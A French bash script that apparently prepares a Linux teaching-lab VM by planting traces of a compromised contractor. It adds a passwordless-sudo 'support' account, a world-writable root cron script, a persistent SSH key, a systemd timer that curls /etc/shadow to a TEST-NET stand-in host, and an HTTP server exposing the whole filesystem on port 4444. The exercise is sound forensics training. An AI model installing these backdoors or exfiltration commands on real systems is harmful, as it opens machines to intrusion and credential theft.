#!/usr/bin/env bash
# prepare-srv.sh — dépose sur l'image « srv » les traces de « l'ancien prestataire » (Linux 1, TP1).
#
# À lancer en root sur la VM srv, une fois installée, AVANT l'export de l'image (.ova) :
#     sudo bash prepare-srv.sh
#
# Tout est inoffensif hors du labo : l'« exfiltration » vise 203.0.113.50 (TEST-NET-3, non routé sur Internet),
# les adresses des « attaquants » sont des plages de documentation (RFC 5737).
# Le script peut être relancé : il ne duplique rien.
set -euo pipefail
[[ $EUID -eq 0 ]] || { echo "À lancer en root." >&2; exit 1; }

DATE_PRESTA="2026-10-20 18:42"

# --- T1 · Compte « support » avec sudo sans mot de passe -------------------------------------
id support &>/dev/null || useradd --create-home --shell /bin/bash --comment "Support prestataire" support
echo 'support:Presta2024!' | chpasswd
echo 'support ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/99-support
chmod 0440 /etc/sudoers.d/99-support
visudo -cf /etc/sudoers.d/99-support >/dev/null || echo "Attention : visudo -c a échoué (sudo-rs ?), vérifier sudo -l -U support." >&2
cat > /home/support/.bash_history <<'EOF'
sudo -i
cat /etc/shadow
curl -s http://203.0.113.50/outils.sh -o /tmp/o.sh
history -c
EOF
chown support:support /home/support/.bash_history

# --- T2 · Script exécuté par root, modifiable par tout le monde -------------------------------
cat > /usr/local/bin/sauvegarde.sh <<'EOF'
#!/bin/sh
# Sauvegarde quotidienne de /etc (prestataire)
tar -czf "/var/backups/etc-$(date +%F).tar.gz" /etc 2>/dev/null
EOF
chmod 0777 /usr/local/bin/sauvegarde.sh
echo '30 2 * * * root /usr/local/bin/sauvegarde.sh' > /etc/cron.d/sauvegarde
chmod 0644 /etc/cron.d/sauvegarde
# Une archive déjà produite par ce script (umask 022 → lisible par tous, /etc/shadow compris) : trouvaille du TP2.
( umask 022; tar -czf /var/backups/etc-2026-10-20.tar.gz /etc 2>/dev/null || true )

# --- T3 · Notes du prestataire, lisibles par tous ---------------------------------------------
install -d -m 0755 /opt/presta
cat > /opt/presta/.notes-intervention.txt <<'EOF'
Intervention srv — notes perso, NE PAS LAISSER SUR LE SERVEUR

- compte support : support / Presta2024!  (sudo sans mot de passe, plus simple)
- ma clé SSH déposée chez valtorine et chez root pour intervenir à distance
- synchro de sécurité vers notre serveur toutes les 10 min (sync-presta)
- port 4444 laissé ouvert pour le debug, à fermer un jour
EOF
chmod 0644 /opt/presta/.notes-intervention.txt
echo "Outils du prestataire" > /opt/presta/LISEZMOI.txt

# --- T4 · Ancien journal d'authentification ---------------------------------------------------
install -d -m 0750 -o root -g adm /var/log/presta
python3 - > /var/log/presta/auth.log.1 <<'PY'
import random
from datetime import datetime, timedelta

random.seed(2026)
debut = datetime(2026, 10, 1)
evenements = []

def instant(jour_min=0, jour_max=19):
    return debut + timedelta(days=random.randint(jour_min, jour_max),
                             seconds=random.randint(0, 86399))

def echec(ip, n, utilisateurs):
    for _ in range(n):
        u = random.choice(utilisateurs)
        existe = u in ("root", "support", "valtorine")
        cible = u if existe else f"invalid user {u}"
        t = instant()
        port = random.randint(30000, 65000)
        if not existe:
            evenements.append((t, f"Invalid user {u} from {ip} port {port}"))
        evenements.append((t + timedelta(seconds=2), f"Failed password for {cible} from {ip} port {port} ssh2"))
        evenements.append((t + timedelta(seconds=3), f"Received disconnect from {ip} port {port}:11: Bye Bye [preauth]"))

echec("198.51.100.23", 312, ["root", "admin", "support", "test", "ubuntu", "oracle"])
echec("203.0.113.77", 95, ["root", "admin", "guest", "pi"])
echec("192.0.2.14", 41, ["root", "postgres", "admin"])
echec("198.51.100.200", 12, ["root", "user"])

# Connexions légitimes de l'administrateur
for _ in range(20):
    t = instant()
    evenements.append((t, f"Accepted publickey for valtorine from 192.168.56.1 port {random.randint(30000, 65000)} ssh2: ED25519 SHA256:q3Vb0kR7xYcLm2nP8sT4wZ1aE6fH9jK5uD0gI3oN2rM"))
    evenements.append((t + timedelta(seconds=1), "pam_unix(sshd:session): session opened for user valtorine(uid=1000) by (uid=0)"))

# La compromission : l'attaquant finit par entrer avec le compte support
t = datetime(2026, 10, 19, 3, 12, 44)
evenements.append((t, "Accepted password for support from 198.51.100.23 port 51812 ssh2"))
evenements.append((t + timedelta(seconds=1), "pam_unix(sshd:session): session opened for user support(uid=1001) by (uid=0)"))

evenements.sort()
for t, message in evenements:
    print(f"{t:%b} {t.day:2d} {t:%H:%M:%S} srv sshd[{random.randint(1000, 99999)}]: {message}")
PY
chown root:adm /var/log/presta/auth.log.1
chmod 0640 /var/log/presta/auth.log.1

# --- T5 · Clé SSH du prestataire chez valtorine et chez root -----------------------------------
tmp=$(mktemp -d)
ssh-keygen -q -t ed25519 -N '' -C 'presta@infogerance-express' -f "$tmp/presta"
for maison in /home/valtorine /root; do
    install -d -m 0700 "$maison/.ssh"
    touch "$maison/.ssh/authorized_keys"
    grep -q 'presta@infogerance-express' "$maison/.ssh/authorized_keys" || cat "$tmp/presta.pub" >> "$maison/.ssh/authorized_keys"
    chmod 0600 "$maison/.ssh/authorized_keys"
done
chown -R valtorine:valtorine /home/valtorine/.ssh
rm -rf "$tmp"   # la clé privée n'est conservée nulle part

# --- T6 · Timer d'« exfiltration » de /etc/shadow ---------------------------------------------
cat > /usr/local/sbin/sync-presta.sh <<'EOF'
#!/bin/sh
# « Synchro de sécurité » du prestataire
curl -s -m 5 -F "f=@/etc/shadow" http://203.0.113.50/upload >/dev/null 2>&1 || true
EOF
chmod 0755 /usr/local/sbin/sync-presta.sh
cat > /etc/systemd/system/sync-presta.service <<'EOF'
[Unit]
Description=Synchronisation de securite (prestataire)

[Service]
Type=oneshot
ExecStart=/usr/local/sbin/sync-presta.sh
EOF
cat > /etc/systemd/system/sync-presta.timer <<'EOF'
[Unit]
Description=Synchronisation de securite toutes les 10 minutes

[Timer]
OnCalendar=*:0/10
Persistent=true

[Install]
WantedBy=timers.target
EOF

# --- T7 · Service « debug » qui expose tout le système de fichiers sur le port 4444 ----------
cat > /etc/systemd/system/presta-debug.service <<'EOF'
[Unit]
Description=Debug distant (prestataire)
After=network.target

[Service]
ExecStart=/usr/bin/python3 -m http.server 4444 --directory /
Restart=always

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable --now sync-presta.timer presta-debug.service

# --- Vieillir les traces ----------------------------------------------------------------------
touch -d "$DATE_PRESTA" /etc/sudoers.d/99-support /usr/local/bin/sauvegarde.sh /etc/cron.d/sauvegarde \
    /opt/presta/.notes-intervention.txt /opt/presta/LISEZMOI.txt /var/log/presta/auth.log.1 \
    /usr/local/sbin/sync-presta.sh /etc/systemd/system/sync-presta.service \
    /etc/systemd/system/sync-presta.timer /etc/systemd/system/presta-debug.service \
    /home/support/.bash_history /var/backups/etc-2026-10-20.tar.gz

echo "Traces déposées. Vérifier : ss -tlnp | grep 4444 ; systemctl list-timers sync-presta.timer"
